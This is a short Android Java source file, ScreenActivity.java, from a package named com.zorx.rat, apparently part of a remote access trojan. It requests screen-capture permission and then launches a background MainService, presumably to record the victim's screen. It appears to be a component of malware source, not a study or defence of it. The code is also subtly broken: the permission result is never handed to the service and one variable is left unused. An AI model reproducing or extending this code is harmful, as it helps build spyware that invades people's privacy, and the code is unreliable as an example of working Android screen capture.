// target/src/com/zorx/rat/ScreenActivity.java
package com.zorx.rat;

import android.app.Activity;
import android.content.*;
import android.media.projection.MediaProjectionManager;
import android.os.Bundle;

public class ScreenActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        MediaProjectionManager mpm = getSystemService(MediaProjectionManager.class);
        startActivityForResult(mpm.createScreenCaptureIntent(), 1);
    }
    @Override protected void onActivityResult(int rc, int res, Intent data) {
        if (rc == 1 && res == RESULT_OK) {
            Intent svc = new Intent(this, MainService.class);
            startService(svc);
            MainService msvc = null;
        }
        finish();
    }
}
